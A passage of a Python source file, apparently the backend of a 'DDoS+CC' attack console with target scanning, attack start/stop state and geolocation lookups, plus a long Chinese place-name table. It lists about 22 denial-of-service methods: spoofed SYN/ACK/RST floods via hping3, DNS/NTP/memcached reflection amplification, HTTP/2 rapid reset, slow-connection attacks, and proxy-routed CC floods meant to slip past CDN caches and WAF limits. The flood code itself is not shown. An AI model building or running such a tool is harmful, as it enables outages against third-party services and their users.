# -*- coding: utf-8 -*-
"""DDoS+CC 控制台后端：HTTP 面板 + 扫描/探测/启停/地理态势接口。"""
import concurrent.futures
import json
import os
import re
import subprocess
import sys
import threading
import time

from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse, parse_qs

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)

import scanner
STATIC = os.path.join(os.path.dirname(os.path.abspath(__file__)), "static")
STATE_FILE = os.path.join(ROOT, ".state.json")
PORT = int(os.environ.get("WEB_PORT", "8899"))

STATE = {
    "target": "", "scan_ports": [], "attack_ports": [], "fingerprints": {},
    "methods": [], "running": False, "started": 0, "probe": {},
    "vital": {}, "geo": {}, "localgeo": {}, "proxygeo": {},
    "scan_time": 0, "scan_progress": 0, "scan_bg": False, "scan_ip": "",
    "scan_status": "idle", "recommend": {},
}
LOCK = threading.Lock()

METHODS = [
    {"id": "syn", "proxy": False, "proxy_note": "L4 原始包，靠 hping3 伪造源 IP，不需要代理池", "cn": "SYN 洪泛", "name": "SYN Flood", "short": "SYN", "layer": "L4", "cat": "ddos",
     "desc": "伪造源 IP 的 TCP SYN 洪泛，耗尽 SYN 队列，适合任意开放 TCP 端口。"},
    {"id": "udp", "proxy": False, "proxy_note": "L4 原始包，直接 UDP 洪泛，不需要代理池", "cn": "UDP 洪泛", "name": "UDP Flood", "short": "UDP", "layer": "L4", "cat": "ddos",
     "desc": "UDP 随机载荷洪泛，打带宽与协议栈，适合 DNS/NTP/游戏端口。"},
    {"id": "ack", "proxy": False, "proxy_note": "L4 原始包，不需要代理池", "cn": "ACK 洪泛", "name": "ACK Flood", "short": "ACK", "layer": "L4", "cat": "ddos",
     "desc": "伪造源 ACK 包洪泛，打防火墙状态表/连接追踪，对过网关目标有效。"},
    {"id": "rst", "proxy": False, "proxy_note": "L4 原始包，不需要代理池", "cn": "RST 洪泛", "name": "RST Flood", "short": "RST", "layer": "L4", "cat": "ddos",
     "desc": "伪造 RST 包冲击目标连接，扰乱已建连接，适合 22/80/443。"},
    {"id": "fin", "proxy": False, "proxy_note": "L4 原始包，不需要代理池", "cn": "FIN 洪泛", "name": "FIN Flood", "short": "FIN", "layer": "L4", "cat": "ddos",
     "desc": "伪造 FIN 包洪泛，打防火墙/IDS 对连接关闭状态的处理逻辑。"},
    {"id": "psh", "proxy": False, "proxy_note": "L4 原始包，不需要代理池", "cn": "PSH 洪泛", "name": "PSH Flood", "short": "PSH", "layer": "L4", "cat": "ddos",
     "desc": "伪造 PSH 包洪泛，迫使目标频繁处理推送数据，消耗 CPU。"},
    {"id": "null", "proxy": False, "proxy_note": "L4 原始包，不需要代理池", "cn": "NULL 洪泛", "name": "NULL Flood", "short": "NULL", "layer": "L4", "cat": "ddos",
     "desc": "无任何标志位的 NULL 包洪泛，绕过部分防火墙规则匹配。"},
    {"id": "xmas", "proxy": False, "proxy_note": "L4 原始包，不需要代理池", "cn": "XMAS 洪泛", "name": "XMAS Flood", "short": "XMAS", "layer": "L4", "cat": "ddos",
     "desc": "FIN+PSH+URG 全标志位 XMAS 包洪泛，打 IDS 规则引擎。"},
    {"id": "synack", "proxy": False, "proxy_note": "L4 原始包，不需要代理池", "cn": "SYN-ACK 洪泛", "name": "SYN-ACK Flood", "short": "SYNA", "layer": "L4", "cat": "ddos",
     "desc": "伪造 SYN-ACK 包洪泛，打防火墙状态机，绕过 SYN 检测。"},
    {"id": "slow", "proxy": True, "proxy_note": "TCP 连接占位，可走代理池发起连接（推荐）", "cn": "慢速连接", "name": "Slowloris", "short": "SLOW", "layer": "L4", "cat": "ddos",
     "desc": "慢速连接占位：握手后不发包，占满连接槽，专治 22/80/443。"},
    {"id": "amp", "proxy": False, "proxy_note": "反射放大用伪造源，不需要代理池", "cn": "反射放大", "name": "反射放大", "short": "AMP", "layer": "L4", "cat": "ddos",
     "desc": "用 DNS/NTP/memcached 反射器把小请求放大成百倍回包。"},
    {"id": "udpfrag", "proxy": False, "proxy_note": "L4 原始包，不需要代理池", "cn": "UDP 分片", "name": "UDP Fragment", "short": "UFRG", "layer": "L4", "cat": "ddos",
     "desc": "UDP 分片洪泛，打目标分片重组缓冲区，绕过部分深度检测。"},
    {"id": "h2", "proxy": False, "proxy_note": "TLS 直连目标 443 做 HTTP/2 重置，不走代理池", "cn": "HTTP/2 重置", "name": "HTTP/2 Reset", "short": "H2", "layer": "L7", "cat": "ddos",
     "desc": "HTTP/2 快速重置流，打爆反代网关流表，仅 443 TLS 有效。"},
    {"id": "slowpost", "proxy": True, "proxy_note": "HTTP 慢速 POST，走代理池", "cn": "慢速 POST", "name": "Slow POST", "short": "POST", "layer": "L7", "cat": "ddos",
     "desc": "慢速 POST 洪泛：声明大 Content-Length 后一点点发，占满后端工作线程。"},
    {"id": "httpflood", "proxy": True, "proxy_note": "HTTP 洪水，走代理池（池非空时 100% 代理）", "cn": "HTTP 洪水", "name": "HTTP Flood", "short": "HTTP", "layer": "L7", "cat": "ddos",
     "desc": "HTTP 洪水：大量 GET/POST 请求直打 80/443/8000/8080，绕过缓存打后端。"},
    {"id": "slowread", "proxy": True, "proxy_note": "HTTP 慢速读取，走代理池", "cn": "慢速读取", "name": "Slow Read", "short": "SREAD", "layer": "L7", "cat": "ddos",
     "desc": "慢速读取：建立连接后极慢地读响应，让服务器发送缓冲一直占满。"},
    {"id": "range", "proxy": True, "proxy_note": "HTTP Range 放大，走代理池", "cn": "Range 放大", "name": "Range Header", "short": "RNG", "layer": "L7", "cat": "ddos",
     "desc": "重复 Range 头请求，放大响应体积，打目标带宽与后端拼装 CPU。"},
    {"id": "cch", "proxy": True, "proxy_note": "CC 基础，走代理池（池非空时 100% 代理）", "cn": "CC 基础", "name": "CC 基础", "short": "CC", "layer": "L7", "cat": "cc",
     "desc": "应用层 CC：随机路径 + 随机参数 + no-cache，绕过 CDN 缓存直打源站动态接口。"},
    {"id": "ccpost", "proxy": True, "proxy_note": "CC POST，走代理池", "cn": "CC POST", "name": "CC POST", "short": "CCP", "layer": "L7", "cat": "cc",
     "desc": "CC POST：伪造登录/搜索表单大量 POST，触发数据库查询，打后端 CPU。"},
    {"id": "ccslow", "proxy": True, "proxy_note": "CC 慢速，走代理池", "cn": "CC 慢速", "name": "CC Slow", "short": "CCS", "layer": "L7", "cat": "cc",
     "desc": "慢速 CC：请求后保持连接极慢读取，占满反代连接池。"},
    {"id": "ccua", "proxy": True, "proxy_note": "CC UA 轮换，走代理池", "cn": "CC UA 轮换", "name": "CC UA 轮换", "short": "CCU", "layer": "L7", "cat": "cc",
     "desc": "CC + UA/Referer 轮换，绕过 WAF 的 UA 频次限制，持续打动态接口。"},
    {"id": "ccjson", "proxy": True, "proxy_note": "CC JSON，走代理池", "cn": "CC JSON", "name": "CC JSON", "short": "CCJ", "layer": "L7", "cat": "cc",
     "desc": "CC JSON：POST application/json 触发 API 解析与后端计算。"},
    {"id": "cchead", "proxy": True, "proxy_note": "CC 大包头，走代理池", "cn": "CC 大包头", "name": "CC Header", "short": "CCH", "layer": "L7", "cat": "cc",
     "desc": "CC 大包头：超长 Cookie/Referer/X-Forwarded-For，打 WAF 解析与日志。"},
]
VALID_METHODS = {m["id"] for m in METHODS}
HOST_RE = re.compile(r"[A-Za-z0-9.\-]{1,253}")
COMMON_PORTS = [21, 22, 23, 25, 53, 80, 110, 143, 443, 445, 993, 995, 3306,
                3389, 5432, 6379, 8080, 8443]


# ---------------- 状态持久化 ----------------
def load_state():
    try:
        with open(STATE_FILE) as f:
            d = json.load(f)
    except Exception:
        return
    STATE["scan_status"] = "idle"
    for k in ("target", "attack_ports", "methods", "scan_ports", "fingerprints", "scan_time"):
        if k in d:
            STATE[k] = d[k]
    if d.get("scan_ports"):
        STATE["scan_progress"] = 100
        STATE["scan_status"] = "done"


def save_state():
    data = {k: STATE.get(k) for k in ("target", "attack_ports", "methods", "scan_ports",
                                      "fingerprints", "scan_time")}
    try:
        with open(STATE_FILE, "w") as f:
            json.dump(data, f)
    except Exception:
        pass


# ---------------- 网络探测 ----------------
def _get(url, timeout=8, data=None):
    import urllib.request
    try:
        req = urllib.request.Request(url, data=json.dumps(data).encode() if data is not None else None)
        if data is not None:
            req.add_header("Content-Type", "application/json")
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.read().decode(errors="ignore")
    except Exception:
        return ""




def local_geo():
    ip = ""
    for src in ("http://ifconfig.me/ip", "http://icanhazip.com", "https://ipinfo.io/ip"):
        t = _get(src, 6).strip().split()
        if t and "." in t[0]:
            ip = t[0]
            break
    if not ip:
        return {}
    try:
        d = json.loads(_get(f"http://ip-api.com/json/{ip}?lang=zh-CN&fields=status,country,city,regionName,lat,lon,isp,query", 8))
        if d.get("status") == "success":
            d["local"] = True
            return friendly_geo(d)
    except Exception:
        pass
    return {"local": True, "query": ip}


def geo_lookup(host):
    try:
        d = json.loads(_get(
            f"http://ip-api.com/json/{host}?lang=zh-CN&fields=status,country,countryCode,regionName,city,lat,lon,isp,org,as,query", 8))
        if d.get("status") == "success":
            return friendly_geo(d)
    except Exception:
        pass
    return {}


# 常用国家/地区中文名（ip-api 返回英文）
CN_COUNTRY = {
    "China": "中国", "Hong Kong": "中国香港", "Taiwan": "中国台湾", "Macao": "中国澳门",
    "United States": "美国", "Japan": "日本", "South Korea": "韩国", "North Korea": "朝鲜",
    "Russia": "俄罗斯", "Germany": "德国", "France": "法国", "United Kingdom": "英国",
    "Netherlands": "荷兰", "Italy": "意大利", "Spain": "西班牙", "Portugal": "葡萄牙",
    "Sweden": "瑞典", "Norway": "挪威", "Finland": "芬兰", "Denmark": "丹麦",
    "Poland": "波兰", "Czechia": "捷克", "Austria": "奥地利", "Switzerland": "瑞士",
    "Belgium": "比利时", "Ireland": "爱尔兰", "Greece": "希腊", "Turkey": "土耳其",
    "Ukraine": "乌克兰", "Romania": "罗马尼亚", "Hungary": "匈牙利", "Bulgaria": "保加利亚",
    "Canada": "加拿大", "Mexico": "墨西哥", "Brazil": "巴西", "Argentina": "阿根廷",
    "Chile": "智利", "Colombia": "哥伦比亚", "Peru": "秘鲁", "Venezuela": "委内瑞拉",
    "India": "印度", "Indonesia": "印度尼西亚", "Malaysia": "马来西亚", "Singapore": "新加坡",
    "Thailand": "泰国", "Vietnam": "越南", "Philippines": "菲律宾", "Pakistan": "巴基斯坦",
    "Bangladesh": "孟加拉国", "Iran": "伊朗", "Iraq": "伊拉克", "Saudi Arabia": "沙特阿拉伯",
    "Israel": "以色列", "Kazakhstan": "哈萨克斯坦", "Australia": "澳大利亚", "New Zealand": "新西兰",
    "Egypt": "埃及", "South Africa": "南非", "Nigeria": "尼日利亚", "Morocco": "摩洛哥",
    "Kenya": "肯尼亚", "Ethiopia": "埃塞俄比亚", "Algeria": "阿尔及利亚", "Tunisia": "突尼斯",
    "United Arab Emirates": "阿联酋", "Qatar": "卡塔尔", "Kuwait": "科威特", "Jordan": "约旦",
    "Lebanon": "黎巴嫩", "Syria": "叙利亚", "Afghanistan": "阿富汗", "Nepal": "尼泊尔",
    "Sri Lanka": "斯里兰卡", "Myanmar": "缅甸", "Cambodia": "柬埔寨", "Laos": "老挝",
    "Mongolia": "蒙古", "Uzbekistan": "乌兹别克斯坦", "Azerbaijan": "阿塞拜疆",
    "Georgia": "格鲁吉亚", "Armenia": "亚美尼亚", "Belarus": "白俄罗斯", "Moldova": "摩尔多瓦",
    "Lithuania": "立陶宛", "Latvia": "拉脱维亚", "Estonia": "爱沙尼亚", "Slovakia": "斯洛伐克",
    "Slovenia": "斯洛文尼亚", "Croatia": "克罗地亚", "Serbia": "塞尔维亚", "Bosnia and Herzegovina": "波黑",
    "Albania": "阿尔巴尼亚", "Macedonia": "北马其顿", "Montenegro": "黑山", "Cyprus": "塞浦路斯",
    "Malta": "马耳他", "Iceland": "冰岛", "Luxembourg": "卢森堡", "Panama": "巴拿马",
    "Costa Rica": "哥斯达黎加", "Guatemala": "危地马拉", "Ecuador": "厄瓜多尔", "Bolivia": "玻利维亚",
    "Paraguay": "巴拉圭", "Uruguay": "乌拉圭", "Cuba": "古巴", "Dominican Republic": "多米尼加",
}
CN_CITY = {
    "Beijing": "北京", "Shanghai": "上海", "Guangzhou": "广州", "Shenzhen": "深圳",
    "Hangzhou": "杭州", "Chengdu": "成都", "Nanjing": "南京", "Wuhan": "武汉",
    "Xi'an": "西安", "Tianjin": "天津", "Chongqing": "重庆", "Suzhou": "苏州",
    "Hong Kong": "香港", "Taipei": "台北", "Taichung": "台中", "Kaohsiung": "高雄",
    "Tokyo": "东京", "Osaka": "大阪", "Seoul": "首尔", "Busan": "釜山",
    "Singapore": "新加坡", "Bangkok": "曼谷", "Kuala Lumpur": "吉隆坡", "Jakarta": "雅加达",
    "Manila": "马尼拉", "Hanoi": "河内", "Ho Chi Minh City": "胡志明市", "Mumbai": "孟买",
    "New Delhi": "新德里", "Hyderabad": "海得拉巴", "Chennai": "金奈", "Kolkata": "加尔各答",
    "Dubai": "迪拜", "Abu Dhabi": "阿布扎比", "Istanbul": "伊斯坦布尔", "Moscow": "莫斯科",
    "Saint Petersburg": "圣彼得堡", "Kiev": "基辅", "Warsaw": "华沙", "Prague": "布拉格",
    "Vienna": "维也纳", "Berlin": "柏林", "Frankfurt am Main": "法兰克福", "Munich": "慕尼黑",
    "Hamburg": "汉堡", "London": "伦敦", "Manchester": "曼彻斯特", "Dublin": "都柏林",
    "Paris": "巴黎", "Marseille": "马赛", "Amsterdam": "阿姆斯特丹", "Rotterdam": "鹿特丹",
    "Brussels": "布鲁塞尔", "Zurich": "苏黎世", "Geneva": "日内瓦", "Madrid": "马德里",
    "Barcelona": "巴塞罗那", "Lisbon": "里斯本", "Rome": "罗马", "Milan": "米兰",
    "Athens": "雅典", "Stockholm": "斯德哥尔摩", "Oslo": "奥斯陆", "Helsinki": "赫尔辛基",
    "Copenhagen": "哥本哈根", "Tallinn": "塔林", "Riga": "里加", "Vilnius": "维尔纽斯",
    "New York": "纽约", "Los Angeles": "洛杉矶", "Chicago": "芝加哥", "Dallas": "达拉斯",
    "Houston": "休斯顿", "Miami": "迈阿密", "Atlanta": "亚特兰大", "Seattle": "西雅图",
    "San Francisco": "旧金山", "San Jose": "圣何塞", "Boston": "波士顿", "Washington": "华盛顿",
    "Philadelphia": "费城", "Denver": "丹佛", "Phoenix": "凤凰城", "Ashburn": "阿什本",
    "Toronto": "多伦多", "Vancouver": "温哥华", "Montreal": "蒙特利尔", "Ottawa": "渥太华",
    "Mexico City": "墨西哥城", "Sao Paulo": "圣保罗", "Rio de Janeiro": "里约热内卢",
    "Buenos Aires": "布宜诺斯艾利斯", "Santiago": "圣地亚哥", "Bogota": "波哥大",
    "Lima": "利马", "Sydney": "悉尼", "Melbourne": "墨尔本", "Brisbane": "布里斯班",
    "Perth": "珀斯", "Auckland": "奥克兰", "Johannesburg": "约翰内斯堡", "Cape Town": "开普敦",
    "Cairo": "开罗", "Lagos": "拉各斯", "Nairobi": "内罗毕", "Casablanca": "卡萨布兰卡",
    "Newark": "纽瓦克", "Austin": "奥斯汀", "Belize City": "伯利兹城", "Fort Worth": "沃斯堡",
    "Charlotte": "夏洛特", "Columbus": "哥伦布", "Indianapolis": "印第安纳波利斯", "Denver": "丹佛",
    "Las Vegas": "拉斯维加斯", "Portland": "波特兰", "Sacramento": "萨克拉门托", "Salt Lake City": "盐湖城",
    "Kansas City": "堪萨斯城", "St. Louis": "圣路易斯", "Nashville": "纳什维尔", "Memphis": "孟菲斯",
    "New Orleans": "新奥尔良", "Orlando": "奥兰多", "Tampa": "坦帕", "Jacksonville": "杰克逊维尔",
    "Pittsburgh": "匹兹堡", "Cincinnati": "辛辛那提", "Cleveland": "克利夫兰", "Detroit": "底特律",
    "Milwaukee": "密尔沃基", "Minneapolis": "明尼阿波利斯", "Omaha": "奥马哈", "Albuquerque": "阿尔伯克基",
    "Tucson": "图森", "Fresno": "弗雷斯诺", "Long Beach": "长滩", "Oakland": "奥克兰",
    "Baltimore": "巴尔的摩", "New York City": "纽约", "Los Angeles": "洛杉矶", "San Diego": "圣迭戈",
    "Riverside": "里弗赛德", "Honolulu": "檀香山", "Anchorage": "安克雷奇", "Buffalo": "水牛城",
    "Providence": "普罗维登斯", "Hartford": "哈特福德", "Richmond": "里士满", "Norfolk": "诺福克",
    "Virginia Beach": "弗吉尼亚海滩", "Raleigh": "罗利", "Greensboro": "格林斯伯勒", "Durham": "达勒姆",
    "Birmingham": "伯明翰", "Baton Rouge": "巴吞鲁日", "Little Rock": "小石城", "Tulsa": "塔尔萨",
    "Wichita": "威奇托", "Boise": "博伊西", "Spokane": "斯波坎", "Reno": "里诺",
    "Edmonton": "埃德蒙顿", "Calgary": "卡尔加里", "Winnipeg": "温尼伯", "Quebec": "魁北克",
    "Hamilton": "汉密尔顿", "Mississauga": "密西沙加", "Brampton": "布兰普顿", "Markham": "万锦",
    "Richmond Hill": "列治文山", "Burnaby": "本拿比", "Surrey": "素里", "Halifax": "哈利法克斯",
    "Saskatoon": "萨斯卡通", "Regina": "里贾纳", "Victoria": "维多利亚", "Gatineau": "加蒂诺",
    "Monterrey": "蒙特雷", "Guadalajara": "瓜达拉哈拉", "Puebla": "普埃布拉", "Tijuana": "蒂华纳",
    "Leon": "莱昂", "Queretaro": "克雷塔罗", "Merida": "梅里达", "Cancun": "坎昆",
    "Porto Alegre": "阿雷格里港", "Belo Horizonte": "贝洛奥里藏特", "Recife": "累西腓",
    "Fortaleza": "福塔莱萨", "Salvador": "萨尔瓦多", "Curitiba": "库里蒂巴", "Manaus": "马瑙斯",
    "Cordoba": "科尔多瓦", "Rosario": "罗萨里奥", "Mendoza": "门多萨", "La Plata": "拉普拉塔",
    "Mar del Plata": "马德普拉塔", "Valparaiso": "瓦尔帕莱索", "Concepcion": "康塞普西翁",
    "Antofagasta": "安托法加斯塔", "Medellin": "麦德林", "Cali": "卡利", "Barranquilla": "巴兰基亚",
    "Cartagena": "卡塔赫纳", "Quito": "基多", "Guayaquil": "瓜亚基尔", "Cuenca": "昆卡",
    "La Paz": "拉巴斯", "Santa Cruz": "圣克鲁斯", "Cochabamba": "科恰班巴", "Asuncion": "亚松森",
    "Montevideo": "蒙得维的亚", "Caracas": "加拉加斯", "Maracaibo": "马拉开波", "Valencia": "瓦伦西亚",
    "Santo Domingo": "圣多明各", "San Juan": "圣胡安", "Havana": "哈瓦那", "Kingston": "金斯敦",
    "Port-au-Prince": "太子港", "San Salvador": "圣萨尔瓦多", "Tegucigalpa": "特古西加尔巴",
    "Managua": "马那瓜", "San Jose": "圣何塞", "Panama City": "巴拿马城",
    "Krakow": "克拉科夫", "Lodz": "罗兹", "Wroclaw": "弗罗茨瓦夫", "Poznan": "波兹南",
    "Gdansk": "格但斯克", "Katowice": "卡托维兹", "Lublin": "卢布林", "Szczecin": "什切青",
    "Brno": "布尔诺", "Ostrava": "俄斯特拉发", "Bratislava": "布拉迪斯拉发", "Kosice": "科希策",
    "Budapest": "布达佩斯", "Debrecen": "德布勒森", "Szeged": "塞格德", "Bucharest": "布加勒斯特",
    "Cluj-Napoca": "克卢日-纳波卡", "Timisoara": "蒂米什瓦拉", "Iasi": "雅西", "Constanta": "康斯坦察",
    "Sofia": "索非亚", "Plovdiv": "普罗夫迪夫", "Varna": "瓦尔纳", "Zagreb": "萨格勒布",
    "Split": "斯普利特", "Ljubljana": "卢布尔雅那", "Sarajevo": "萨拉热窝", "Skopje": "斯科普里",
    "Tirana": "地拉那", "Podgorica": "波德戈里察", "Belgrade": "贝尔格莱德", "Novi Sad": "诺维萨德",
    "Nis": "尼什", "Thessaloniki": "塞萨洛尼基", "Patras": "帕特雷", "Heraklion": "伊拉克利翁",
    "The Hague": "海牙", "Utrecht": "乌得勒支", "Eindhoven": "埃因霍温", "Groningen": "格罗宁根",
    "Antwerp": "安特卫普", "Ghent": "根特", "Liege": "列日", "Bruges": "布鲁日",
    "Lyon": "里昂", "Toulouse": "图卢兹", "Nice": "尼斯", "Nantes": "南特",
    "Strasbourg": "斯特拉斯堡", "Bordeaux": "波尔多", "Lille": "里尔", "Rennes": "雷恩",
    "Reims": "兰斯", "Toulon": "土伦", "Grenoble": "格勒诺布尔", "Dijon": "第戎",
    "Naples": "那不勒斯", "Turin": "都灵", "Palermo": "巴勒莫", "Genoa": "热那亚",
    "Bologna": "博洛尼亚", "Florence": "佛罗伦萨", "Catania": "卡塔尼亚", "Venice": "威尼斯",
    "Verona": "维罗纳", "Seville": "塞维利亚", "Malaga": "马拉加", "Bilbao": "毕尔巴鄂",
    "Granada": "格拉纳达", "Zaragoza": "萨拉戈萨", "Porto": "波尔图", "Braga": "布拉加",
    "Coimbra": "科英布拉", "Faro": "法鲁", "Birmingham": "伯明翰", "Leeds": "利兹",
    "Glasgow": "格拉斯哥", "Liverpool": "利物浦", "Newcastle": "纽卡斯尔", "Sheffield": "谢菲尔德",
    "Bristol": "布里斯托", "Nottingham": "诺丁汉", "Leicester": "莱斯特", "Coventry": "考文垂",
    "Belfast": "贝尔法斯特", "Cardiff": "加的夫", "Edinburgh": "爱丁堡", "Southampton": "南安普顿",
    "Cologne": "科隆", "Dusseldorf": "杜塞尔多夫", "Dortmund": "多特蒙德", "Essen": "埃森",
    "Bremen": "不来梅", "Dresden": "德累斯顿", "Leipzig": "莱比锡", "Hannover": "汉诺威",
    "Nuremberg": "纽伦堡", "Stuttgart": "斯图加特", "Karlsruhe": "卡尔斯鲁厄", "Mannheim": "曼海姆",
    "Bern": "伯尔尼", "Basel": "巴塞尔", "Lausanne": "洛桑", "Lucerne": "卢塞恩",
    "Innsbruck": "因斯布鲁克", "Salzburg": "萨尔茨堡", "Graz": "格拉茨", "Linz": "林茨",
    "Gothenburg": "哥德堡", "Malmo": "马尔默", "Uppsala": "乌普萨拉", "Bergen": "卑尔根",
    "Stavanger": "斯塔万格", "Trondheim": "特隆赫姆", "Aarhus": "奥胡斯", "Odense": "欧登塞",
    "Tampere": "坦佩雷", "Turku": "图尔库", "Oulu": "奥卢", "Tartu": "塔尔图",
    "Kaunas": "考纳斯", "Klaipeda": "克莱佩达", "Daugavpils": "陶格夫匹尔斯", "Kharkiv": "哈尔科夫",
    "Odessa": "敖德萨", "Dnipro": "第聂伯罗", "Lviv": "利沃夫", "Zaporizhzhia": "扎波罗热",
    "Minsk": "明斯克", "Gomel": "戈梅利", "Chisinau": "基希讷乌", "Vladivostok": "符拉迪沃斯托克",
    "Yekaterinburg": "叶卡捷琳堡", "Novosibirsk": "新西伯利亚", "Kazan": "喀山",
    "Nizhny Novgorod": "下诺夫哥罗德", "Chelyabinsk": "车里雅宾斯克", "Samara": "萨马拉",
    "Omsk": "鄂木斯克", "Rostov-on-Don": "顿河畔罗斯托夫", "Ufa": "乌法", "Krasnoyarsk": "克拉斯诺亚尔斯克",
    "Voronezh": "沃罗涅日", "Perm": "彼尔姆", "Volgograd": "伏尔加格勒", "Saratov": "萨拉托夫",
    "Tyumen": "秋明", "Tolyatti": "托里亚蒂", "Sochi": "索契", "Murmansk": "摩尔曼斯克",
    "Tbilisi": "第比利斯", "Batumi": "巴统", "Yerevan": "埃里温", "Baku": "巴库",
    "Astana": "阿斯塔纳", "Almaty": "阿拉木图", "Shymkent": "奇姆肯特", "Atyrau": "阿特劳",
    "Tashkent": "塔什干", "Samarkand": "撒马尔罕", "Bishkek": "比什凯克", "Dushanbe": "杜尚别",
    "Ashgabat": "阿什哈巴德", "Tehran": "德黑兰", "Mashhad": "马什哈德", "Isfahan": "伊斯法罕",
    "Shiraz": "设拉子", "Tabriz": "大不里士", "Karaj": "卡拉季", "Baghdad": "巴格达",
    "Basra": "巴士拉", "Erbil": "埃尔比勒", "Mosul": "摩苏尔", "Amman": "安曼",
    "Zarqa": "扎尔卡", "Beirut": "贝鲁特", "Tripoli": "的黎波里", "Damascus": "大马士革",
    "Aleppo": "阿勒颇", "Homs": "霍姆斯", "Riyadh": "利雅得", "Jeddah": "吉达",
    "Mecca": "麦加", "Medina": "麦地那", "Dammam": "达曼", "Doha": "多哈",
    "Kuwait City": "科威特城", "Manama": "麦纳麦", "Muscat": "马斯喀特", "Sanaa": "萨那",
    "Aden": "亚丁", "Tel Aviv": "特拉维夫", "Jerusalem": "耶路撒冷", "Haifa": "海法",
    "Kathmandu": "加德满都", "Pokhara": "博卡拉", "Dhaka": "达卡", "Chittagong": "吉大港",
    "Colombo": "科伦坡", "Kandy": "康提", "Karachi": "卡拉奇", "Lahore": "拉合尔",
    "Islamabad": "伊斯兰堡", "Rawalpindi": "拉瓦尔品第", "Peshawar": "白沙瓦", "Quetta": "奎达",
    "Kabul": "喀布尔", "Kandahar": "坎大哈", "Yangon": "仰光", "Mandalay": "曼德勒",
    "Naypyidaw": "内比都", "Phnom Penh": "金边", "Siem Reap": "暹粒", "Vientiane": "万象",
    "Bandar Seri Begawan": "斯里巴加湾", "Dili": "帝力", "Chiang Mai": "清迈",
    "Pattaya": "芭堤雅", "Phuket": "普吉", "Da Nang": "岘港", "Hue": "顺化",
    "Hai Phong": "海防", "Can Tho": "芹苴", "Cebu City": "宿务", "Davao": "达沃",
    "Quezon City": "奎松市", "Surabaya": "泗水", "Bandung": "万隆", "Medan": "棉兰",
    "Semarang": "三宝垄", "Makassar": "望加锡", "Denpasar": "登巴萨", "Palembang": "巨港",
    "Johor Bahru": "新山", "Penang": "槟城", "Ipoh": "怡保", "Kuching": "古晋",
    "Kota Kinabalu": "亚庇", "Malacca": "马六甲", "Ahmedabad": "艾哈迈达巴德",
    "Pune": "浦那", "Surat": "苏拉特", "Jaipur": "斋浦尔", "Lucknow": "勒克瑙",
    "Kanpur": "坎普尔", "Nagpur": "那格浦尔", "Indore": "印多尔", "Thane": "塔纳",
    "Bhopal": "博帕尔", "Visakhapatnam": "维沙卡帕特南", "Patna": "巴特那", "Vadodara": "瓦多达拉",
    "Noida": "诺伊达", "Gurgaon": "古尔冈", "Faridabad": "法里达巴德", "Agra": "阿格拉",
    "Ulaanbaatar": "乌兰巴托", "Darkhan": "达尔汗", "Pyongyang": "平壤",
    "Daejeon": "大田", "Gwangju": "光州", "Daegu": "大邱", "Ulsan": "蔚山",
    "Incheon": "仁川", "Suwon": "水原", "Jeju": "济州", "Changwon": "昌原",
    "Yokohama": "横滨", "Nagoya": "名古屋", "Kyoto": "京都", "Kobe": "神户",
    "Fukuoka": "福冈", "Sapporo": "札幌", "Sendai": "仙台", "Hiroshima": "广岛",
    "Naha": "那霸", "Kitakyushu": "北九州", "Chiba": "千叶", "Kawasaki": "川崎",
    "Saitama": "埼玉", "Nara": "奈良", "Niigata": "新潟", "Shizuoka": "静冈",
    "Okayama": "冈山", "Matsuyama": "松山", "Kumamoto": "熊本", "Osaka-shi": "大阪",
    "Auckland": "奥克兰", "Wellington": "惠灵顿", "Christchurch": "基督城", "Hamilton": "汉密尔顿",
    "Dunedin": "达尼丁", "Tauranga": "陶朗加", "Napier": "内皮尔", "Queenstown": "皇后镇",
    "Gold Coast": "黄金海岸", "Canberra": "堪培拉", "Adelaide": "阿德莱德", "Hobart": "霍巴特",
    "Darwin": "达尔文", "Newcastle": "纽卡斯尔", "Wollongong": "卧龙岗", "Cairns": "凯恩斯",
    "Townsville": "汤斯维尔", "Alice Springs": "爱丽斯泉", "Port Moresby": "莫尔斯比港",
    "Suva": "苏瓦", "Nuku'alofa": "努库阿洛法", "Apia": "阿皮亚", "Papeete": "帕皮提",
    "Noumea": "努美阿", "Honiara": "霍尼亚拉", "Port Vila": "维拉港", "Lagos": "拉各斯",
    "Ibadan": "伊巴丹", "Kano": "卡诺", "Abuja": "阿布贾", "Port Harcourt": "哈科特港",
    "Accra": "阿克拉", "Kumasi": "库马西", "Abidjan": "阿比让", "Dakar": "达喀尔",
    "Bamako": "巴马科", "Nairobi": "内罗毕", "Mombasa": "蒙巴萨", "Kisumu": "基苏木",
    "Addis Ababa": "亚的斯亚贝巴", "Dire Dawa": "德雷达瓦", "Dar es Salaam": "达累斯萨拉姆",
    "Dodoma": "多多马", "Arusha": "阿鲁沙", "Kampala": "坎帕拉", "Kigali": "基加利",
    "Bujumbura": "布琼布拉", "Marsabit": "马萨比特", "Mogadishu": "摩加迪沙", "Khartoum": "喀土穆",
    "Omdurman": "乌姆杜尔曼", "Tripoli": "的黎波里", "Benghazi": "班加西", "Misrata": "米苏拉塔",
    "Tunis": "突尼斯", "Sfax": "斯法克斯", "Sousse": "苏塞", "Algiers": "阿尔及尔",
    "Oran": "奥兰", "Constantine": "君士坦丁", "Rabat": "拉巴特", "Casablanca": "卡萨布兰卡",
    "Marrakesh": "马拉喀什", "Fez": "非斯", "Tangier": "丹吉尔", "Agadir": "阿加迪尔",
    "Nouakchott": "努瓦克肖特", "Bamako": "巴马科", "Ouagadougou": "瓦加杜古", "Niamey": "尼亚美",
    "N'Djamena": "恩贾梅纳", "Bangui": "班吉", "Yaounde": "雅温得", "Douala": "杜阿拉",
    "Libreville": "利伯维尔", "Malabo": "马拉博", "Brazzaville": "布拉柴维尔", "Kinshasa": "金沙萨",
    "Luanda": "罗安达", "Lusaka": "卢萨卡", "Harare": "哈拉雷", "Bulawayo": "布拉瓦约",
    "Gaborone": "哈博罗内", "Windhoek": "温得和克", "Maputo": "马普托", "Beira": "贝拉",
    "Antananarivo": "塔那那利佛", "Port Louis": "路易港", "Victoria": "维多利亚",
    "Johannesburg": "约翰内斯堡", "Pretoria": "比勒陀利亚", "Durban": "德班",
    "Port Elizabeth": "伊丽莎白港", "Bloemfontein": "布隆方丹", "Cape Town": "开普敦",

}


def friendly_geo(d):
    """把 ip-api 的 country/city 转成中文；未知城市回退到中文省/国家名"""
    if not isinstance(d, dict):
        return d
    c = d.get("country") or ""
    if c in CN_COUNTRY:
